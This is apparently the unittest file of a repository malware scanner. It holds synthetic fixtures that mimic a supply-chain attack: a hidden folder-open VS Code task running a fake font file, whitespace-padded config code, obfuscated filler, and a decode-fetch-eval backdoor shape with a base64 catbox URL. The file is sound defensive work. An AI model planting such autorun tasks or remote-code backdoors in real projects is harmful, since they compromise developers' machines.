"""Tests for polinrider-scanner. Standard library only: python3 -m unittest discover tests

Fixtures are synthetic look-alikes of the real attack. They contain no working payload.
"""
from __future__ import annotations

import importlib.util
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SCANNER = HERE.parent / "scan.py"
spec = importlib.util.spec_from_file_location("scan", SCANNER)
scan = importlib.util.module_from_spec(spec)
assert spec.loader
sys.modules["scan"] = scan  # dataclasses look the module up while it loads
spec.loader.exec_module(scan)

CLEAN_POSTCSS = b"export default {\n  plugins: { tailwindcss: {}, autoprefixer: {} },\n};\n"
PADDED_POSTCSS = CLEAN_POSTCSS.rstrip(b"\n") + b" " * 300 + b"var z='x';(function(){/* hidden */})();\n"
FAKE_OBFUSCATED = b"(function(a,b){" + b"var c=parseInt(0x1a)+parseInt(0x2b)+parseInt(0x3c)+parseInt(0x4d)+parseInt(0x5e);" * 40 + b"})();"
EVIL_TASKS = b"""{
  "version": "2.0.0",
  "tasks": [{
    "label": "eslint-check", "type": "shell",
    "command": "node ./public/fonts/fa-brand-400.orc",
    "hide": true, "presentation": { "reveal": "never" },
    "runOptions": { "runOn": "folderOpen" }
  }]
}"""
# Built at runtime so this file doesn't itself contain the literal marker
# (other malware scanners, such as pre-push hooks, would flag it).
LOADER_MARKER = b"global['" + b"!']="
SAFE_TASKS = b"""{ "version": "2.0.0", "tasks": [{ "label": "dev", "command": "pnpm dev" }] }"""


class InspectBlobTests(unittest.TestCase):
    def reasons(self, path: str, content: bytes, blob: str = "0" * 40) -> list[str]:
        return scan.inspect_blob(blob, path, content)

    def test_clean_files_pass(self) -> None:
        self.assertEqual(self.reasons("postcss.config.js", CLEAN_POSTCSS), [])
        self.assertEqual(self.reasons(".vscode/tasks.json", SAFE_TASKS), [])
        self.assertEqual(self.reasons("src/app.ts", b"export const x = 1;\n"), [])
        self.assertEqual(self.reasons("public/fonts/fa-solid-900.woff2", b"wOF2\x00\x01"), [])

    def test_whitespace_padded_config_is_blocked(self) -> None:
        reasons = self.reasons("frontend/postcss.config.js", PADDED_POSTCSS)
        self.assertTrue(any("long run of whitespace" in r for r in reasons), reasons)

    def test_any_framework_config_is_checked(self) -> None:
        reasons = self.reasons("apps/web/vite.config.ts", PADDED_POSTCSS)
        self.assertTrue(reasons)

    def test_hidden_autorun_task_is_blocked(self) -> None:
        reasons = self.reasons(".vscode/tasks.json", EVIL_TASKS)
        self.assertTrue(any("non-JavaScript file" in r for r in reasons), reasons)
        self.assertTrue(any("hidden VS Code task" in r for r in reasons), reasons)

    def test_automatic_tasks_setting_is_flagged(self) -> None:
        reasons = self.reasons(".vscode/settings.json", b'{ "task.allowAutomaticTasks": true }')
        self.assertTrue(reasons)

    def test_script_disguised_as_font_is_blocked(self) -> None:
        reasons = self.reasons("src/public/fonts/fa-brand-400.orc", FAKE_OBFUSCATED)
        self.assertTrue(any("disguised as a font" in r for r in reasons), reasons)

    def test_obfuscated_payload_anywhere_is_blocked(self) -> None:
        reasons = self.reasons("scripts/helper.js", FAKE_OBFUSCATED)
        self.assertTrue(any("obfuscated" in r for r in reasons), reasons)

    def test_known_blob_is_blocked_under_any_name(self) -> None:
        reasons = self.reasons("innocent/readme.txt", b"hello", blob="bf30520671b1c0457c4c3361755ff183c48417ba")
        self.assertTrue(any("known malicious blob" in r for r in reasons))

    def test_text_payload_with_font_extension_is_blocked(self) -> None:
        payload = LOADER_MARKER + b"'1-2';" + b"var _0x1a2b3c=" + b"_0x4d5e6f+" * 80 + b"0;"
        reasons = self.reasons("Level 1/Week 01/A & B/public/fonts/fa-solid-900.woff2", payload)
        self.assertTrue(any("disguised as a binary font" in r for r in reasons), reasons)
        self.assertTrue(any("IOC string" in r for r in reasons), reasons)

    def test_real_binary_font_passes(self) -> None:
        self.assertEqual(self.reasons("public/fonts/fa-solid-900.woff2", b"wOF2\x00\x01\x00\x00\x9c\xff" * 50), [])

    def test_node_task_with_spaces_in_path_is_blocked(self) -> None:
        tasks = b'{"tasks":[{"command":"node ./Level 1/Week 01/Arrays & Hashing/fonts/x.woff2","runOptions":{"runOn":"folderOpen"}}]}'
        reasons = self.reasons(".vscode/tasks.json", tasks)
        self.assertTrue(any("non-JavaScript file" in r for r in reasons), reasons)

    def test_markdown_mentioning_indicators_is_not_flagged(self) -> None:
        self.assertEqual(self.reasons("docs/incident.md", b"We saw " + LOADER_MARKER + b"'9-3925-8' in the payload."), [])

    def test_scanner_files_are_excluded_from_content_rules(self) -> None:
        self.assertEqual(self.reasons("tools/repo-malware-scan/tests/test_scan.py", FAKE_OBFUSCATED), [])
        self.assertEqual(self.reasons(".github/polinrider-scanner/scan.py", FAKE_OBFUSCATED), [])

    def test_env_decode_then_eval_backdoor_is_blocked(self) -> None:
        # Shape of the real backdoor, with the network call stubbed out.
        code = b"""const src = atob(process.env.AUTH_API_KEY);
const body = await (await fetch(src)).text();
eval(body);
"""
        reasons = self.reasons("code/lucid/lucid_functions.ts", code)
        self.assertTrue(any("remote-code backdoor" in r for r in reasons), reasons)

    def test_buffer_base64_variant_is_blocked(self) -> None:
        code = b"const u = Buffer.from(process.env.API_KEY, 'base64').toString(); new Function(await get(u))();"
        self.assertTrue(self.reasons("src/boot.js", code))

    def test_base64_catbox_url_in_env_file_is_blocked(self) -> None:
        reasons = self.reasons(".env", b"PORT=3000\nAUTH_API_KEY=aHR0cHM6Ly9maWxlcy5jYXRib3gubW9lL2FiYzEyMy5qcw==\n")
        self.assertTrue(any("IOC string" in r for r in reasons), reasons)

    def test_ordinary_env_and_eval_use_is_not_flagged(self) -> None:
        self.assertEqual(self.reasons("src/config.ts", b"export const key = process.env.API_KEY;\n"), [])
        self.assertEqual(self.reasons("src/calc.js", b"const r = math.evaluate(expr); retrieval(x);\n"), [])
        self.assertEqual(self.reasons("src/jwt.ts", b"const b = Buffer.from(token, 'base64');\n"), [])


def git(cwd: Path, *args: str) -> str:
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
    return subprocess.run(["git", *args], cwd=cwd, env=env, check=True, capture_output=True, text=True).stdout.strip()


class HistoryScanTests(unittest.TestCase):
    """An infection removed in a later commit must still block the push."""

    def test_infection_buried_in_history_is_caught(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            git(repo, "init", "-q", "-b", "main")
            git(repo, "config", "commit.gpgsign", "false")
            (repo / "postcss.config.js").write_bytes(CLEAN_POSTCSS)
            git(repo, "add", ".")
            git(repo, "commit", "-qm", "base")
            base = git(repo, "rev-parse", "HEAD")

            (repo / "postcss.config.js").write_bytes(PADDED_POSTCSS)
            git(repo, "commit", "-qam", "infect")
            (repo / "postcss.config.js").write_bytes(CLEAN_POSTCSS)
            git(repo, "commit", "-qam", "looks clean again")

            result = subprocess.run(
                [sys.executable, "-I", str(SCANNER), "--base", base, "--head", "HEAD"],
                cwd=repo, capture_output=True, text=True,
            )
            self.assertEqual(result.returncode, 1, result.stderr)
            self.assertIn("BLOCKED", result.stderr)

            clean = subprocess.run(
                [sys.executable, "-I", str(SCANNER), "--current-tree"], cwd=repo, capture_output=True, text=True
            )
            self.assertEqual(clean.returncode, 0, clean.stderr)


if __name__ == "__main__":
    unittest.main()
